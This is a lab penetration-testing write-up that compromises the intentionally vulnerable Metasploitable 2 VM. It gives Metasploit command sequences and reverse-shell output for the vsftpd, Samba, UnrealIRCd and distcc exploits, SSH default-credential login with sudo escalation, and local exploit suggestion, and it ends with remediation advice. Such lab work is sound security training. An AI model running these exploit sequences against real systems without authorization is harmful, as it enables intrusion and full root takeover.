# Metasploitable 2 — Full Compromise Writeup

| | |
|---|---|
| **Platform** | Self-hosted lab (Rapid7 Metasploitable 2) |
| **Target** | 192.168.242.132 |
| **Attacker host** | 192.168.242.128 |
| **Category** | Penetration Testing / Multi-vulnerability |
| **Tools** | Nmap 7.99, Metasploit Framework 6.5.3-dev |

![ifconfig](images/01-ifconfig.png)

## TL;DR

A full nmap scan of Metasploitable 2 surfaced a long list of intentionally vulnerable services. Four separate services (vsftpd, Samba, UnrealIRCd, and a weak SSH credential combined with a sudo misconfiguration) each led to immediate, unauthenticated **root** access. A fifth service (distcc) only granted a low-privilege `daemon` shell, which was then enumerated for local privilege escalation using Metasploit's `local_exploit_suggester`.

---

## 1. Reconnaissance

```bash
nmap -sS -sV -sC -p- -oN metasploitable2_fullscan.txt 192.168.242.132
```

![Nmap scan — ports 21-53](images/02-nmap-scan-part1.png)
![Nmap scan — OS detection and remaining ports](images/03-nmap-scan-part4-os.png)

Key findings from the scan:

| Port | Service | Version | Notable Finding |
|---|---|---|---|
| 21 | ftp | vsftpd 2.3.4 | Known backdoor (CVE-2011-2523) |
| 22 | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 | — |
| 23 | telnet | Linux telnetd | Cleartext credentials |
| 25 | smtp | Postfix smtpd | — |
| 53 | domain | ISC BIND 9.4.2 | — |
| 80 | http | Apache 2.2.8 (Ubuntu) DAV/2 | — |
| 111 | rpcbind | — | — |
| 139/445 | netbios-ssn | Samba smbd 3.0.20-Debian | Known backdoor (CVE-2007-2447) |
| 512/513/514 | exec/login/shell | r-services | Legacy, weak auth |
| 1099 | java-rmi | GNU Classpath grmiregistry | — |
| 1524 | bindshell | Metasploitable root shell | Pre-existing backdoor listener |
| 2049 | nfs | — | — |
| 2121 | ftp | ProFTPD 1.3.1 | — |
| 3306 | mysql | MySQL 5.0.51a-3ubuntu5 | — |
| 3632 | distccd | distcc v1 (GNU 4.2.4) | No authentication (CVE-2004-2687) |
| 5432 | postgresql | PostgreSQL 8.3.0-8.3.7 | — |
| 5900 | vnc | VNC (protocol 3.3) | Weak authentication |
| 6667/6697 | irc | UnrealIRCd | Known backdoor (CVE-2010-2075) |
| 8009 | ajp13 | Apache Jserv 1.3 | Potential Ghostcat |
| 8180 | http | Apache Tomcat/Coyote 5.5 | — |
| 8787 | drb | Ruby DRb (Ruby 1.8) | Insecure remote object access |

The host runs Ubuntu 8.04 with Linux kernel **2.6.24-16-server** (confirmed during exploitation) — a kernel from 2008 with numerous known local privilege escalation vulnerabilities, independent of the application-layer issues below.

## 2. vsftpd 2.3.4 Backdoor (CVE-2011-2523)

Between 2011-06-30 and 2011-07-03 the official vsftpd 2.3.4 source archive was compromised and replaced with a backdoored version. Sending a username containing `:)` triggers a listening shell on TCP port 6200.

![msf search vsftpd](images/04-msf-search-vsftpd.png)
![vsftpd module options](images/05-vsftpd-module-options.png)

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(vsftpd_234_backdoor) > set RHOSTS 192.168.242.132
msf exploit(vsftpd_234_backdoor) > set LHOST 192.168.242.128
msf exploit(vsftpd_234_backdoor) > run
```

![vsftpd run — root shell](images/06-vsftpd-run-success-root.png)

```
[+] 192.168.242.132:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (192.168.242.128:4444 -> 192.168.242.132:47389)

meterpreter > getuid
Server username: root

meterpreter > shell
whoami
root
```

**Impact:** Full remote root access, no authentication required.

## 3. SSH Weak Credentials + Sudo Misconfiguration

OpenSSH itself had no RCE flaw. Instead, access came from the documented default `msfadmin:msfadmin` credential, found with a small targeted wordlist instead of a full brute-force.

![ssh_login module options](images/07-ssh-login-module-options.png)

```
msf > use auxiliary/scanner/ssh/ssh_login
msf auxiliary(scanner/ssh/ssh_login) > set RHOSTS 192.168.242.132
msf auxiliary(scanner/ssh/ssh_login) > set USER_FILE users_small.txt
msf auxiliary(scanner/ssh/ssh_login) > set PASS_FILE pass_small.txt
msf auxiliary(scanner/ssh/ssh_login) > set STOP_ON_SUCCESS true
msf auxiliary(scanner/ssh/ssh_login) > run
```

![SSH brute-force success](images/08-ssh-bruteforce-success.png)

```
[+] Success: 'msfadmin:msfadmin'
[*] SSH session 1 opened (192.168.242.128:36279 -> 192.168.242.132:22)
```

Local enumeration (`uname -a`, `sudo -l`) revealed an unrestricted sudo grant:

![sudo -l: (ALL) ALL](images/09-sudo-l-all-all.png)

```
$ sudo -l
User msfadmin may run the following commands on this host:
    (ALL) ALL

$ sudo su
whoami
root
```

**Impact:** Weak credentials escalated to full root control through an unrestricted sudo grant.

## 4. Samba "username map script" Command Injection (CVE-2007-2447)

The `username map script` option in `smb.conf` fails to sanitize shell metacharacters injected via the username field during SMB session setup.

![Samba usermap_script search and run](images/10-samba-usermap-search-run.png)

```
msf > use exploit/multi/samba/usermap_script
msf exploit(usermap_script) > set RHOSTS 192.168.242.132
msf exploit(usermap_script) > set PAYLOAD cmd/unix/reverse
msf exploit(usermap_script) > set LHOST 192.168.242.128
msf exploit(usermap_script) > set LPORT 4444
msf exploit(usermap_script) > run
```

![whoami root / id uid=0](images/11-samba-root-proof.png)

```
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:47611)
whoami
root
id
uid=0(root) gid=0(root)
```

**Impact:** Full remote root access, no authentication and no privilege escalation required.

## 5. UnrealIRCd 3.2.8.1 Backdoor (CVE-2010-2075)

Between November 2009 and June 2010 the official UnrealIRCd 3.2.8.1 source archive was replaced with a compromised version. The backdoor executes arbitrary commands prefixed with `AB` in any IRC message.

```
msf > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf exploit(unreal_ircd_3281_backdoor) > set RHOSTS 192.168.242.132
msf exploit(unreal_ircd_3281_backdoor) > set RPORT 6667
msf exploit(unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/reverse
msf exploit(unreal_ircd_3281_backdoor) > set LHOST 192.168.242.128
msf exploit(unreal_ircd_3281_backdoor) > set LPORT 4444
msf exploit(unreal_ircd_3281_backdoor) > run
```

![UnrealIRCd run — root shell](images/12-unrealircd-run-success.png)

```
[+] 192.168.242.132:6667 - The target appears to be vulnerable. UnrealIRCd detected after registration
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:49009)
whoami
root
id
uid=0(root) gid=0(root)
```

**Impact:** Full remote root access, no authentication and no privilege escalation required.

## 6. distcc Daemon Command Execution (CVE-2004-2687) + Privilege Escalation

distcc distributes compilation jobs across machines with no authentication, allowing arbitrary command execution by any remote client. Unlike the previous four vulnerabilities, this one did **not** yield immediate root.

```
msf > use exploit/unix/misc/distcc_exec
msf exploit(distcc_exec) > set RHOSTS 192.168.242.132
msf exploit(distcc_exec) > set RPORT 3632
msf exploit(distcc_exec) > set PAYLOAD cmd/unix/reverse
msf exploit(distcc_exec) > set LHOST 192.168.242.128
msf exploit(distcc_exec) > set LPORT 4444
msf exploit(distcc_exec) > run
```

![whoami: daemon](images/13-distcc-daemon-whoami.png)

```
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:35089)
whoami
daemon
id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

`sudo -l` for the `daemon` account required a password that is not known — unlike `msfadmin`, this is a system account with no usable credential:

![sudo -l password prompt for daemon](images/14-distcc-sudo-l-password-prompt.png)

### Upgrading to Meterpreter for local enumeration

The plain command shell can't run Metasploit's post-exploitation recon modules, so it was upgraded to a full Meterpreter session:

```
msf exploit(distcc_exec) > sessions -u 1
```

![shell_to_meterpreter upgrade](images/15-shell-to-meterpreter-upgrade.png)

```
[*] Meterpreter session 2 opened (192.168.242.128:4433 -> 192.168.242.132:35059)
```

### Local exploit suggestion

```
msf > use post/multi/recon/local_exploit_suggester
msf post(multi/recon/local_exploit_suggester) > set SESSION 2
msf post(multi/recon/local_exploit_suggester) > run
```

![local_exploit_suggester results](images/16-local-exploit-suggester-results.png)

Several viable local privilege escalation paths were identified, including:

```
[+] exploit/unix/local/setuid_nmap: The target is vulnerable. /usr/bin/nmap is setuid
[+] exploit/linux/local/glibc_ld_audit_dso_load_priv_esc
[+] exploit/linux/local/netfilter_priv_esc_ipv4
[+] exploit/linux/local/su_login
```

`exploit/unix/local/setuid_nmap` was selected as the lowest-risk option — a setuid misconfiguration rather than a kernel-level exploit:

![setuid_nmap module loaded](images/17-setuid-nmap-module-loaded.png)

> **Note:** this escalation step was still in progress at the time of writing. This section will be updated with the final root-shell proof once completed.

---

## Summary of Findings

| # | Vulnerability | Port | Access Gained |
|---|---|---|---|
| 1 | vsftpd 2.3.4 Backdoor | 21 | Root (direct) |
| 2 | SSH Weak Credentials + sudo misconfig | 22 | User → Root |
| 3 | Samba usermap_script | 139/445 | Root (direct) |
| 4 | UnrealIRCd Backdoor | 6667 | Root (direct) |
| 5 | distcc Command Execution | 3632 | daemon user; escalation via setuid_nmap in progress |

## Takeaways

- Two of the five vulnerabilities (vsftpd, UnrealIRCd) were intentionally planted **supply-chain backdoors** in official source archives — a reminder to verify package checksums against vendor-published hashes before installing.
- `username map script` in Samba should never be enabled unless strictly necessary, and must never pass unsanitized input to a shell.
- An unrestricted `(ALL) ALL` sudo grant turns any credential compromise into full root compromise — least privilege matters even on "throwaway" accounts.
- A plain command shell can't run Metasploit's post-exploitation modules; upgrading to Meterpreter (`sessions -u`) unlocks tools like `local_exploit_suggester` that would otherwise require manual kernel-version research.
- Patching and credential hygiene alone would have blocked four of the five paths to compromise on this host.

## Remediation Recommendations

- **vsftpd:** Upgrade to a current, officially signed release; verify package checksums before installing.
- **SSH:** Enforce strong/unique passwords or key-based auth only; remove unused default accounts (`msfadmin`).
- **sudo:** Remove the `(ALL) ALL` grant; restrict sudo to the specific commands each role actually needs.
- **Samba:** Upgrade to a patched version; disable `username map script` unless strictly required.
- **UnrealIRCd:** Upgrade to a current release from the official, verified source; verify checksums post-download.
- **distcc:** Never expose the daemon to untrusted networks; bind to localhost/trusted network only and enable its access controls.
- **General:** Apply all OS/kernel updates (2.6.24 carries unpatched local privesc vulnerabilities, e.g. CVE-2009-1185); remove setuid bits from binaries (e.g. `nmap`) that don't need them.
- **Network-level:** Restrict access to all identified services to trusted hosts only; this VM should never be exposed to an untrusted or production network.
